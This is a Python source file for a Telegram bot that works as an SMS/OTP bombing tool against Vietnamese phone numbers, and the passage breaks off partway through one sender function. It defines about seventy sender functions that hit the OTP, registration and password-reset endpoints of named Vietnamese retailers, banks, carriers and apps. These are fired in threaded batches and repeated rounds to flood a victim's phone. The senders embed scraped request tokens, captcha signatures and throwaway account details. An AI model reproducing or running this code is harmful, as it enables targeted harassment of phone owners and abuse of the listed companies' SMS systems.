import os
import time
import random
import threading
import asyncio
import aiohttp
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from typing import Dict, List
import re
from collections import deque

import telebot
from telebot.types import Message
from flask import Flask
import requests

# CONFIG
TOKEN = os.environ.get('TELEGRAM_BOT_TOKEN')
if not TOKEN or ':' not in TOKEN:
    raise ValueError("Thieu hoac sai TELEGRAM_BOT_TOKEN")

bot = telebot.TeleBot(TOKEN)

# TĂNG TỐC ĐỘ TỐI ĐA
MAX_CONCURRENT_TARGETS = 100000  # Giữ nguyên
MAX_THREADS_PER_TARGET = 500  # Giảm xuống để tránh quá tải CPU
BATCH_SIZE = 50  # Gửi theo batch để tối ưu
DELAY_BETWEEN_ROUNDS_SEC = (0.3, 0.8)  # Giảm delay

# CACHE và OPTIMIZATION
session_cache = {}
request_timeout = aiohttp.ClientTimeout(total=8)
active_jobs = {}
jobs_lock = threading.Lock()

# KIEM TRA SO DIEN THOAI VN (tối ưu hơn)
PHONE_PATTERN = re.compile(r'^0(3[2-9]|5[689]|7[06-9]|8[1-689]|9[0-9])[0-9]{7}$')
def is_valid_vn_phone(phone: str) -> bool:
    phone = re.sub(r'[\s\-\+]', '', phone)
    if phone.startswith('+84'):
        phone = '0' + phone[3:]
    return bool(PHONE_PATTERN.match(phone)) if phone.startswith('0') else False

# TẠO SESSION POOL
def get_session():
    thread_id = threading.get_ident()
    if thread_id not in session_cache:
        session = requests.Session()
        session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'application/json, text/plain, */*',
            'Accept-Language': 'vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7',
            'Connection': 'keep-alive'
        })
        # Tối ưu connection pool
        adapter = requests.adapters.HTTPAdapter(
            pool_connections=100,
            pool_maxsize=100,
            max_retries=2,
            pool_block=False
        )
        session.mount('http://', adapter)
        session.mount('https://', adapter)
        session_cache[thread_id] = session
    return session_cache[thread_id]

# ASYNC VERSION CHO CÁC HÀM GỬI OTP
async def send_otp_async(session, fn_name, fn, phone):
    try:
        # Gọi hàm sync trong thread pool để không block
        loop = asyncio.get_event_loop()
        result = await loop.run_in_executor(None, fn, phone)
        return fn_name, True
    except Exception as e:
        return fn_name, False

# HÀM GỬI OTP THEO BATCH
async def send_batch_otp(phone: str, senders_batch: List):
    tasks = []
    connector = aiohttp.TCPConnector(limit=100, ttl_dns_cache=300)
    
    async with aiohttp.ClientSession(connector=connector, timeout=request_timeout) as session:
        for fn_name, fn in senders_batch:
            task = send_async_wrapper(session, fn_name, fn, phone)
            tasks.append(task)
        
        results = await asyncio.gather(*tasks, return_exceptions=True)
    
    return [r for r in results if isinstance(r, tuple) and r[1]]

async def send_async_wrapper(session, fn_name, fn, phone):
    """Wrapper để gọi các hàm sync trong async context"""
    try:
        loop = asyncio.get_event_loop()
        await loop.run_in_executor(None, fn, phone)
        return fn_name, True
    except:
        return fn_name, False

# GOM NHÓM CÁC HÀM GỬI OTP THEO LOẠI ĐỂ TỐI ƯU
ALL_SENDERS = [
    # Nhóm 1: Các hàm nhanh
    ("sapo", lambda p: send_otp_via_sapo(p)),
    ("viettel", lambda p: send_otp_via_viettel(p)),
    ("medicare", lambda p: send_otp_via_medicare(p)),
    ("tv360", lambda p: send_otp_via_tv360(p)),
    ("dienmayxanh", lambda p: send_otp_via_dienmayxanh(p)),
    ("kingfoodmart", lambda p: send_otp_via_kingfoodmart(p)),
    ("mocha", lambda p: send_otp_via_mocha(p)),
    ("fptdk", lambda p: send_otp_via_fptdk(p)),
    ("fptmk", lambda p: send_otp_via_fptmk(p)),
    ("VIEON", lambda p: send_otp_via_VIEON(p)),
    ("ghn", lambda p: send_otp_via_ghn(p)),
    ("lottemart", lambda p: send_otp_via_lottemart(p)),
    ("DONGCRE", lambda p: send_otp_via_DONGCRE(p)),
    ("shopee", lambda p: send_otp_via_shopee(p)),
    ("TGDD", lambda p: send_otp_via_TGDD(p)),
    ("fptshop", lambda p: send_otp_via_fptshop(p)),
    ("WinMart", lambda p: send_otp_via_WinMart(p)),
    ("vietloan", lambda p: send_otp_via_vietloan(p)),
    ("lozi", lambda p: send_otp_via_lozi(p)),
    ("F88", lambda p: send_otp_via_F88(p)),
    ("spacet", lambda p: send_otp_via_spacet(p)),
    ("vinpearl", lambda p: send_otp_via_vinpearl(p)),
    ("traveloka", lambda p: send_otp_via_traveloka(p)),
    ("dongplus", lambda p: send_otp_via_dongplus(p)),
    ("longchau", lambda p: send_otp_via_longchau(p)),
    ("longchau1", lambda p: send_otp_via_longchau1(p)),
    ("galaxyplay", lambda p: send_otp_via_galaxyplay(p)),
    ("emartmall", lambda p: send_otp_via_emartmall(p)),
    ("ahamove", lambda p: send_otp_via_ahamove(p)),
    ("ViettelMoney", lambda p: send_otp_via_ViettelMoney(p)),
    ("xanhsmsms", lambda p: send_otp_via_xanhsmsms(p)),
    ("xanhsmzalo", lambda p: send_otp_via_xanhsmzalo(p)),
    ("popeyes", lambda p: send_otp_via_popeyes(p)),
    ("ACHECKIN", lambda p: send_otp_via_ACHECKIN(p)),
    ("APPOTA", lambda p: send_otp_via_APPOTA(p)),
    ("Watsons", lambda p: send_otp_via_Watsons(p)),
    ("hoangphuc", lambda p: send_otp_via_hoangphuc(p)),
    ("fmcomvn", lambda p: send_otp_via_fmcomvn(p)),
    ("Reebokvn", lambda p: send_otp_via_Reebokvn(p)),
    ("thefaceshop", lambda p: send_otp_via_thefaceshop(p)),
    ("BEAUTYBOX", lambda p: send_otp_via_BEAUTYBOX(p)),
    ("winmart", lambda p: send_otp_via_winmart(p)),
    ("medicare2", lambda p: send_otp_via_medicare(p)),
    ("futabus", lambda p: send_otp_via_futabus(p)),
    ("ViettelPost", lambda p: send_otp_via_ViettelPost(p)),
    ("myviettel2", lambda p: send_otp_via_myviettel2(p)),
    ("myviettel3", lambda p: send_otp_via_myviettel3(p)),
    ("TOKYOLIFE", lambda p: send_otp_via_TOKYOLIFE(p)),
    ("30shine", lambda p: send_otp_via_30shine(p)),
    ("Cathaylife", lambda p: send_otp_via_Cathaylife(p)),
    ("dominos", lambda p: send_otp_via_dominos(p)),
    ("vinamilk", lambda p: send_otp_via_vinamilk(p)),
    ("vietloan2", lambda p: send_otp_via_vietloan2(p)),
    ("batdongsan", lambda p: send_otp_via_batdongsan(p)),
    ("GUMAC", lambda p: send_otp_via_GUMAC(p)),
    ("mutosi", lambda p: send_otp_via_mutosi(p)),
    ("mutosi1", lambda p: send_otp_via_mutosi1(p)),
    ("vietair", lambda p: send_otp_via_vietair(p)),
    ("FAHASA", lambda p: send_otp_via_FAHASA(p)),
    ("hopiness", lambda p: send_otp_via_hopiness(p)),
    ("modcha35", lambda p: send_otp_via_modcha35(p)),
    ("Bibabo", lambda p: send_otp_via_Bibabo(p)),
    ("MOCA", lambda p: send_otp_via_MOCA(p)),
    ("pantio", lambda p: send_otp_via_pantio(p)),
    ("Routine", lambda p: send_otp_via_Routine(p)),
    ("vayvnd", lambda p: send_otp_via_vayvnd(p)),
    ("tima", lambda p: send_otp_via_tima(p)),
    ("moneygo", lambda p: send_otp_via_moneygo(p)),
    ("takomo", lambda p: send_otp_via_takomo(p)),
    ("paynet", lambda p: send_otp_via_paynet(p)),
    ("pico", lambda p: send_otp_via_pico(p)),
    ("PNJ", lambda p: send_otp_via_PNJ(p)),
    ("TINIWORLD", lambda p: send_otp_via_TINIWORLD(p)),
]

# CHIA NHÓM CÁC HÀM GỬI
SENDER_BATCHES = [ALL_SENDERS[i:i+BATCH_SIZE] for i in range(0, len(ALL_SENDERS), BATCH_SIZE)]

# OPTIMIZED SPAM WORKER
def spam_worker(phone: str, total_rounds: int, stop_event: threading.Event):
    for round_num in range(1, total_rounds + 1):
        if stop_event.is_set():
            print(f"[{phone}] Stopped at round {round_num}")
            break

        # Gửi theo batch để tối ưu
        for batch_idx, batch in enumerate(SENDER_BATCHES):
            if stop_event.is_set():
                break
            
            # Chạy batch với ThreadPoolExecutor
            with ThreadPoolExecutor(max_workers=min(MAX_THREADS_PER_TARGET, len(batch))) as executor:
                futures = []
                for name, func in batch:
                    futures.append(executor.submit(func, phone))
                
                # Đợi tất cả hoàn thành nhưng không block lâu
                for future in as_completed(futures, timeout=5):
                    try:
                        future.result(timeout=2)
                    except:
                        pass
        
        # Delay giữa các round
        if round_num < total_rounds:
            delay = random.uniform(*DELAY_BETWEEN_ROUNDS_SEC)
            time.sleep(delay)

    with jobs_lock:
        active_jobs.pop(phone, None)

# CÁC HÀM GỬI OTP GỐC (giữ nguyên nhưng thêm session pool)
def send_otp_via_sapo(phone: str):
    try:
        session = get_session()
        data = {'phonenumber': phone}
        r = session.post('https://www.sapo.vn/fnb/sendotp', data=data, timeout=5)
    except:
        pass

def send_otp_via_viettel(phone: str):
    try:
        session = get_session()
        json_data = {'phone': phone, 'typeCode': 'DI_DONG', 'type': 'otp_login'}
        session.post('https://viettel.vn/api/getOTPLoginCommon', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_medicare(phone: str):
    try:
        session = get_session()
        json_data = {'mobile': phone, 'mobile_country_prefix': '84'}
        session.post('https://medicare.vn/api/otp', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_tv360(phone: str):
    try:
        session = get_session()
        json_data = {'msisdn': phone}
        session.post('https://tv360.vn/public/v1/auth/get-otp-login', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_dienmayxanh(phone: str):
    try:
        session = get_session()
        data = {
            'phoneNumber': phone,
            'isReSend': 'false',
            'sendOTPType': '1',
            '__RequestVerificationToken': 'CfDJ8LmkDaXB2QlCm0k7EtaCd5Ri89ZiNhfmFcY9XtYAjjDirvSdcYRdWZG8hw_ch4w5eMUQc0d_fRDOu0QzDWE_fHeK8txJRRqbPmgZ61U70owDeZCkCDABV3jc45D8wyJ5wfbHpS-0YjALBHW3TKFiAxU',
        }
        session.post('https://www.dienmayxanh.com/lich-su-mua-hang/LoginV2/GetVerifyCode', data=data, timeout=5)
    except:
        pass

def send_otp_via_kingfoodmart(phone: str):
    try:
        session = get_session()
        json_data = {
            'operationName': 'SendOtp',
            'variables': {
                'input': {
                    'phone': phone,
                    'captchaSignature': 'HFMWt2IhJSLQ4zZ39DH0FSHgMLOxYwQwwZegMOc2R2RQwIQypiSQULVRtGIjBfOCdVY2k1VRh0VRgJFidaNSkFWlMJSF1kO2FNHkJkZk40DVBVJ2VuHmIiQy4AL15HVRhxWRcIGXcoCVYqWGQ2NWoPUxoAcGoNOQESVj1PIhUiUEosSlwHPEZ1BXlYOXVIOXQbEWJRGWkjWAkCUysD',
                },
            },
            'query': 'mutation SendOtp($input: SendOtpInput!) {\n  sendOtp(input: $input) {\n    otpTrackingId\n    __typename\n  }\n}',
        }
        session.post('https://api.onelife.vn/v1/gateway/', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_mocha(phone: str):
    try:
        session = get_session()
        params = {
            'msisdn': phone,
            'languageCode': 'vi',
        }
        session.post('https://apivideo.mocha.com.vn/onMediaBackendBiz/mochavideo/getOtp', params=params, timeout=5)
    except:
        pass

def send_otp_via_fptdk(phone: str):
    try:
        session = get_session()
        json_data = {
            'phone': phone,
            'country_code': 'VN',
            'client_id': 'vKyPNd1iWHodQVknxcvZoWz74295wnk8',
        }
        session.post('https://api.fptplay.net/api/v7.1_w/user/otp/register_otp?st=HvBYCEmniTEnRLxYzaiHyg&amp;e=1722340953&amp;device=Microsoft%20Edge(version%253A127.0.0.0)&amp;drm=1', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_fptmk(phone: str):
    try:
        session = get_session()
        json_data = {
            'phone': phone,
            'country_code': 'VN',
            'client_id': 'vKyPNd1iWHodQVknxcvZoWz74295wnk8',
        }
        session.post('https://api.fptplay.net/api/v7.1_w/user/otp/reset_password_otp?st=0X65mEX0NBfn2pAmdMIC1g&amp;e=1722365955&amp;device=Microsoft%20Edge(version%253A127.0.0.0)&amp;drm=1', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_VIEON(phone: str):
    try:
        session = get_session()
        params = {
            'platform': 'web',
            'ui': '012021',
        }
        json_data = {
            'username': phone,
            'country_code': 'VN',
            'model': 'Windows 10',
            'device_id': 'f812a55d1d5ee2b87a927833df2608bc',
            'device_name': 'Edge/127',
            'device_type': 'desktop',
            'platform': 'web',
            'ui': '012021',
        }
        session.post('https://api.vieon.vn/backend/user/v2/register', params=params, json=json_data, timeout=5)
    except:
        pass

def send_otp_via_ghn(phone: str):
    try:
        session = get_session()
        json_data = {
            'phone': phone,
            'type': 'register',
        }
        session.post('https://online-gateway.ghn.vn/sso/public-api/v2/client/sendotp', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_lottemart(phone: str):
    try:
        session = get_session()
        json_data = {
            'username': phone,
            'case': 'register',
        }
        session.post('https://www.lottemart.vn/v1/p/mart/bos/vi_bdg/V1/mart-sms/sendotp', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_DONGCRE(phone: str):
    try:
        session = get_session()
        json_data = {
            'login': phone,
            'trackingId': 'Kqoeash6OaH5e7nZHEBdTjrpAM4IiV4V9F8DldL6sByr7wKEIyAkjNoJ2d5sJ6i2',
        }
        session.post('https://api.vayvnd.vn/v2/users/password-reset', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_shopee(phone: str):
    try:
        session = get_session()
        json_data = {
            'operation': 8,
            'encrypted_phone': '',
            'phone': phone,
            'supported_channels': [1, 2, 3, 6, 0, 5],
            'support_session': True,
        }
        session.post('https://shopee.vn/api/v4/otp/get_settings_v2', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_TGDD(phone: str):
    try:
        session = get_session()
        data = {
            'phoneNumber': phone,
            'isReSend': 'false',
            'sendOTPType': '1',
            '__RequestVerificationToken': 'CfDJ8AFHr2lS7PNCsmzvEMPceBO-ZX6s3L-YhIxAw0xqFv-R-dLlDbUCVqqC8BRUAutzAlPV47xgFShcM8H3HG1dOE1VFoU_oKzyadMJK7YizsANGTcMx00GIlOi4oyc5lC5iuXHrbeWBgHEmbsjhkeGuMs',
        }
        session.post('https://www.thegioididong.com/lich-su-mua-hang/LoginV2/GetVerifyCode', data=data, timeout=5)
    except:
        pass

def send_otp_via_fptshop(phone: str):
    try:
        session = get_session()
        json_data = {
            'fromSys': 'WEBKHICT',
            'otpType': '0',
            'phoneNumber': phone,
        }
        session.post('https://papi.fptshop.com.vn/gw/is/user/new-send-verification', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_WinMart(phone: str):
    try:
        session = get_session()
        json_data = {
            'firstName': 'Nguyá»…n Quang Ngá»c',
            'phoneNumber': phone,
            'masanReferralCode': '',
            'dobDate': '2024-07-26',
            'gender': 'Male',
        }
        session.post('https://api-crownx.winmart.vn/iam/api/v1/user/register', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_vietloan(phone: str):
    try:
        session = get_session()
        data = {
            'phone': phone,
            '_token': 'XPEgEGJyFjeAr4r2LbqtwHcTPzu8EDNPB5jykdyi',
        }
        session.post('https://vietloan.vn/register/phone-resend', data=data, timeout=5)
    except:
        pass

def send_otp_via_lozi(phone: str):
    try:
        session = get_session()
        json_data = {
            'countryCode': '84',
            'phoneNumber': phone,
        }
        session.post('https://mocha.lozi.vn/v1/invites/use-app', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_F88(phone: str):
    try:
        session = get_session()
        json_data = {
            'FullName': 'Nguyen Van A',
            'Phone': phone,
            'DistrictCode': '024',
            'ProvinceCode': '02',
            'AssetType': 'Car',
            'IsChoose': '1',
            'ShopCode': '',
            'Url': 'https://f88.vn/lp/vay-theo-luong-thu-nhap-cong-nhan',
            'FormType': 1,
        }
        session.post('https://api.f88.vn/growth/webf88vn/api/v1/Pawn', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_spacet(phone: str):
    try:
        session = get_session()
        json_data = {'phone': phone}
        session.post('https://api.spacet.vn/www/user/phone', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_vinpearl(phone: str):
    try:
        session = get_session()
        json_data = {
            'channel': 'vpt',
            'username': phone,
            'type': 1,
            'OtpChannel': 1,
        }
        session.post('https://booking-identity-api.vinpearl.com/api/frontend/externallogin/send-otp', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_traveloka(phone: str):
    try:
        session = get_session()
        if phone.startswith('09'):
            phone = '+84' + phone[1:]
        json_data = {
            'fields': [],
            'data': {
                'userLoginMethod': 'PN',
                'username': phone,
            },
            'clientInterface': 'desktop',
        }
        session.post('https://www.traveloka.com/api/v2/user/signup', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_dongplus(phone: str):
    try:
        session = get_session()
        json_data = {'mobile_phone': phone}
        session.post('https://api.dongplus.vn/api/v2/user/check-phone', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_longchau(phone: str):
    try:
        session = get_session()
        json_data = {
            'phoneNumber': phone,
            'otpType': 0,
            'fromSys': 'WEBKHLC',
        }
        session.post('https://api.nhathuoclongchau.com.vn/lccus/is/user/new-send-verification', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_longchau1(phone: str):
    try:
        session = get_session()
        json_data = {
            'phoneNumber': phone,
            'otpType': 1,
            'fromSys': 'WEBKHLC',
        }
        session.post('https://api.nhathuoclongchau.com.vn/lccus/is/user/new-send-verification', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_galaxyplay(phone: str):
    try:
        session = get_session()
        params = {'phone': phone}
        session.post('https://api.glxplay.io/account/phone/verify', params=params, timeout=5)
    except:
        pass

def send_otp_via_emartmall(phone: str):
    try:
        session = get_session()
        data = {'mobile': phone}
        session.post('https://emartmall.com.vn/index.php?route=account/register/smsRegister', data=data, timeout=5)
    except:
        pass

def send_otp_via_ahamove(phone: str):
    try:
        session = get_session()
        json_data = {
            'mobile': phone,
            'country_code': 'VN',
            'firebase_sms_auth': True,
        }
        session.post('https://api.ahamove.com/api/v3/public/user/login', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_ViettelMoney(phone: str):
    try:
        session = get_session()
        payload = {
            "identityType": "msisdn",
            "identityValue": phone,
            "type": "REGISTER"
        }
        session.post("https://api8.viettelpay.vn/customer/v2/accounts/register", json=payload, timeout=5)
    except:
        pass

def send_otp_via_xanhsmsms(phone: str):
    try:
        session = get_session()
        if phone.startswith('09') or phone.startswith('03'):
            phone = '+84' + phone[1:]
        params = {'aud': "user_app", 'platform': "ios"}
        payload = {"is_forgot_password": False, "phone": phone, "provider": "VIET_GUYS"}
        session.post("https://api.gsm-api.net/auth/v1/public/otp/send", params=params, json=payload, timeout=5)
    except:
        pass

def send_otp_via_xanhsmzalo(phone: str):
    try:
        session = get_session()
        if phone.startswith('09') or phone.startswith('03'):
            phone = '+84' + phone[1:]
        params = {'platform': "ios", 'aud': "user_app"}
        payload = {"phone": phone, "is_forgot_password": False, "provider": "ZNS_ZALO"}
        session.post("https://api.gsm-api.net/auth/v1/public/otp/send", params=params, json=payload, timeout=5)
    except:
        pass

def send_otp_via_popeyes(phone: str):
    try:
        session = get_session()
        json_data = {
            'phone': phone,
            'firstName': 'Nguyá»…n',
            'lastName': 'Ngá»c',
            'email': 'th456do1g110@hotmail.com',
            'password': 'et_SECUREID()',
        }
        session.post('https://api.popeyes.vn/api/v1/register', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_ACHECKIN(phone: str):
    try:
        session = get_session()
        payload3 = {
            "operationName": "RequestVoiceOTP",
            "variables": {
                "phone_number": phone,
                "action": "REGISTER",
                "hash": "6af5e4ed78ee57fe21f0d405c752798f"
            },
            "query": "mutation RequestVoiceOTP($phone_number: String!, $action: REQUEST_VOICE_OTP_ACTION!, $hash: String!) {\n  requestVoiceOTP(phone_number: $phone_number, action: $action, hash: $hash)\n}\n"
        }
        session.post("https://id.acheckin.vn/api/graphql/v2/mobile", json=payload3, timeout=5)
    except:
        pass

def send_otp_via_APPOTA(phone: str):
    try:
        session = get_session()
        payload3 = {
            "phone_number": phone,
            "sender": "SMS",
            "ts": 1722417441,
            "signature": "5a17345149daf29d917de285cf0bf202457576b99c68132e158237f5caec85a5"
        }
        session.post("https://api.gw.ewallet.appota.com/v2/users/register/get_verify_code", json=payload3, timeout=5)
    except:
        pass

def send_otp_via_Watsons(phone: str):
    try:
        session = get_session()
        params = {'lang': "vi"}
        payload = {
            "otpTokenRequest": {
                "action": "REGISTRATION",
                "type": "SMS",
                "countryCode": "84",
                "target": phone
            },
            "defaultAddress": {
                "mobileNumberCountryCode": "84",
                "mobileNumber": phone
            },
            "mobileNumber": phone
        }
        session.post("https://www10.watsons.vn/api/v2/wtcvn/forms/mobileRegistrationForm/steps/wtcvn_mobileRegistrationForm_step1/validateAndPrepareNextStep", params=params, json=payload, timeout=5)
    except:
        pass

def send_otp_via_hoangphuc(phone: str):
    try:
        session = get_session()
        data = {
            'action_type': '1',
            'tel': phone,
        }
        session.post('https://hoang-phuc.com/advancedlogin/otp/sendotp/', data=data, timeout=5)
    except:
        pass

def send_otp_via_fmcomvn(phone: str):
    try:
        session = get_session()
        json_data = {
            'Phone': phone,
            'LatOfMap': '106',
            'LongOfMap': '108',
            'Browser': '',
        }
        session.post('https://api.fmplus.com.vn/api/1.0/auth/verify/send-otp-v2', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_Reebokvn(phone: str):
    try:
        session = get_session()
        json_data = {'phoneNumber': phone}
        session.post('https://reebok-api.hsv-tech.io/client/phone-verification/request-verification', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_thefaceshop(phone: str):
    try:
        session = get_session()
        json_data = {'phoneNumber': phone}
        session.post('https://tfs-api.hsv-tech.io/client/phone-verification/request-verification', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_BEAUTYBOX(phone: str):
    try:
        session = get_session()
        json_data = {'phoneNumber': phone}
        session.post('https://beautybox-api.hsv-tech.io/client/phone-verification/request-verification', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_winmart(phone: str):
    try:
        session = get_session()
        json_data = {
            'firstName': 'Nguyá»…n Quang Ngá»c',
            'phoneNumber': phone,
            'masanReferralCode': '',
            'dobDate': '2000-02-05',
            'gender': 'Male',
        }
        session.post('https://api-crownx.winmart.vn/iam/api/v1/user/register', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_futabus(phone: str):
    try:
        session = get_session()
        json_data = {
            'phoneNumber': phone,
            'deviceId': 'd46a74f1-09b9-4db6-b022-aaa9d87e11ed',
            'use_for': 'LOGIN',
        }
        session.post('https://api.vato.vn/api/authenticate/request_code', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_ViettelPost(phone: str):
    try:
        session = get_session()
        data = {
            'FormRegister.FullName': 'Nguyá»…n Quang Ngá»c',
            'FormRegister.Phone': phone,
            'FormRegister.Password': 'BEAUTYBOX12a@',
            'FormRegister.ConfirmPassword': 'BEAUTYBOX12a@',
            'ReturnUrl': '/connect/authorize/callback?client_id=vtp.web&amp;secret=vtp-web&amp;scope=openid%20profile%20se-public-api%20offline_access&amp;response_type=id_token%20token&amp;state=abc&amp;redirect_uri=https%3A%2F%2Fviettelpost.vn%2Fstart%2Flogin&amp;nonce=3r25st1hpummjj42ig7zmt',
            'ConfirmOtpType': 'Register',
            'FormRegister.IsRegisterFromPhone': 'true',
            '__RequestVerificationToken': 'CfDJ8ASZJlA33dJMoWx8wnezdv8kQF_TsFhcp3PSmVMgL4cFBdDdGs-g35Tm7OsyC3m_0Z1euQaHjJ12RKwIZ9W6nZ9ByBew4Qn49WIN8i8UecSrnHXhWprzW9hpRmOi4k_f5WQbgXyA9h0bgipkYiJjfoc',
        }
        session.post('https://id.viettelpost.vn/Account/SendOTPByPhone', data=data, timeout=5)
    except:
        pass

def send_otp_via_myviettel2(phone: str):
    try:
        session = get_session()
        json_data = {
            'msisdn': phone,
            'type': 'register',
        }
        session.post('https://viettel.vn/api/get-otp-contract-mobile', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_myviettel3(phone: str):
    try:
        session = get_session()
        json_data = {'msisdn': phone}
        session.post('https://viettel.vn/api/get-otp', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_TOKYOLIFE(phone: str):
    try:
        session = get_session()
        json_data = {
            'phone_number': phone,
            'name': 'Nguyá»…n Quang Ngá»c',
            'password': 'pUL3.GFSd4MWYXp',
            'email': 'reggg10tb@gmail.com',
            'birthday': '2002-03-12',
            'gender': 'male',
        }
        session.post('https://api-prod.tokyolife.vn/khachhang-api/api/v1/auth/register', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_30shine(phone: str):
    try:
        session = get_session()
        json_data = {'phone': phone}
        session.post('https://ls6trhs5kh.execute-api.ap-southeast-1.amazonaws.com/Prod/otp/send', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_Cathaylife(phone: str):
    try:
        session = get_session()
        data = {
            'memberMap': f'{{"userName":"rancellramseyis792@gmail.com","password":"traveLo@a123","birthday":"03/07/2001","certificateNumber":"034202008372","phone":"{phone}","email":"rancellramseyis792@gmail.com","LINK_FROM":"signUp2","memberID":"","CUSTOMER_NAME":"Nguyá»…n Quang Ngá»c"}}',
            'OTP_TYPE': 'P',
            'LANGS': 'vi_VN',
        }
        session.post('https://www.cathaylife.com.vn/CPWeb/servlet/HttpDispatcher/CPZ1_0110/reSendOTP', data=data, timeout=5)
    except:
        pass

def send_otp_via_dominos(phone: str):
    try:
        session = get_session()
        json_data = {
            'phone_number': phone,
            'email': 'rancellramseyis792@gmail.com',
            'type': 0,
            'is_register': True,
        }
        session.post('https://dominos.vn/api/v1/users/send-otp', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_vinamilk(phone: str):
    try:
        session = get_session()
        data = f'{{"type":"register","phone":"{phone}"}}'
        session.post('https://new.vinamilk.com.vn/api/account/getotp', data=data, timeout=5)
    except:
        pass

def send_otp_via_vietloan2(phone: str):
    try:
        session = get_session()
        data = {
            'phone': phone,
            '_token': '0fgGIpezZElNb6On3gIr9jwFGxdY64YGrF8bAeNU',
        }
        session.post('https://vietloan.vn/register/phone-resend', data=data, timeout=5)
    except:
        pass

def send_otp_via_batdongsan(phone: str):
    try:
        session = get_session()
        params = {'phoneNumber': phone}
        session.get('https://batdongsan.com.vn/user-management-service/api/v1/Otp/SendToRegister', params=params, timeout=5)
    except:
        pass

def send_otp_via_GUMAC(phone: str):
    try:
        session = get_session()
        json_data = {'phone': phone}
        session.post('https://cms.gumac.vn/api/v1/customers/verify-phone-number', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_mutosi(phone: str):
    try:
        session = get_session()
        json_data = {
            'name': 'hÃ&nbsp; kháº£i',
            'phone': phone,
            'password': 'Vjyy1234@',
            'confirm_password': 'Vjyy1234@',
            'firstname': None,
            'lastname': None,
            'verify_otp': 0,
            'store_token': '226b116857c2788c685c66bf601222b56bdc3751b4f44b944361e84b2b1f002b',
            'email': 'dÄ‘@gmail.com',
            'birthday': '2006-02-13',
            'accept_the_terms': 1,
            'receive_promotion': 1,
        }
        session.post('https://api-omni.mutosi.com/client/auth/register', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_mutosi1(phone: str):
    try:
        session = get_session()
        json_data = {
            'phone': phone,
            'token': '03AFcWeA4O6j16gs8gKD9Zvb-gkvoC-kBTVH1xtMZrMmjfODRDkXlTkAzqS6z0cT_96PI4W-sLoELf2xrLnCpN0YvCs3q90pa8Hq52u2dIqknP5o7ZY-5isVxiouDyBbtPsQEzaVdXm0KXmAYPn0K-wy1rKYSAQWm96AVyKwsoAlFoWpgFeTHt_-J8cGBmpWcVcmOPg-D4-EirZ5J1cAGs6UtmKW9PkVZRHHwqX-tIv59digmt-KuxGcytzrCiuGqv6Rk8H52tiVzyNTtQRg6JmLpxe7VCfXEqJarPiR15tcxoo1RamCtFMkwesLd39wHBDHxoyiUah0P4NLbqHU1KYISeKbGiuZKB2baetxWItDkfZ5RCWIt5vcXXeF0TF7EkTQt635L7r1wc4O4p1I-vwapHFcBoWSStMOdjQPIokkGGo9EE-APAfAtWQjZXc4H7W3Aaj0mTLpRpZBV0TE9BssughbVXkj5JtekaSOrjrqnU0tKeNOnGv25iCg11IplsxBSr846YvJxIJqhTvoY6qbpFZymJgFe53vwtJhRktA3jGEkCFRdpFmtw6IMbfgaFxGsrMb2wkl6armSvVyxx9YKRYkwNCezXzRghV8ZtLHzKwbFgA6ESFRoIHwDIRuup4Da2Bxq4f2351XamwzEQnha6ekDE2GJbTw',
            'source': 'web_consumers',
        }
        session.post('https://api-omni.mutosi.com/client/auth/reset-password/send-phone', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_vietair(phone: str):
    try:
        session = get_session()
        data = {
            'op': 'PACKAGE_HTTP_POST',
            'path_ajax_post': '/service03/sms/get',
            'package_name': 'PK_FD_SMS_OTP',
            'object_name': 'INS',
            'P_MOBILE': phone,
            'P_TYPE_ACTIVE_CODE': 'DANG_KY_NHAN_OTP',
        }
        session.post('https://vietair.com.vn/Handler/CoreHandler.ashx', data=data, timeout=5)
    except:
        pass

def send_otp_via_FAHASA(phone: str):
    try:
        session = get_session()
        data = {'phone': phone}
        session.post('https://www.fahasa.com/ajaxlogin/ajax/checkPhone', data=data, timeout=5)
    except:
        pass

def send_otp_via_hopiness(phone: str):
    try:
        session = get_session()
        data = {
            'action': 'verify-registration-info',
            'phoneNumber': phone,
            'refCode': '',
        }
        session.post('https://shopiness.vn/ajax/user', data=data, timeout=5)
    except:
        pass

def send_otp_via_modcha35(phone: str):
    try:
        session = get_session()
        payload = f"clientType=ios&amp;countryCode=VN&amp;device=iPhone15%2C3&amp;os_version=iOS_17.0.2&amp;platform=ios&amp;revision=11224&amp;username={phone}&amp;version=1.28"
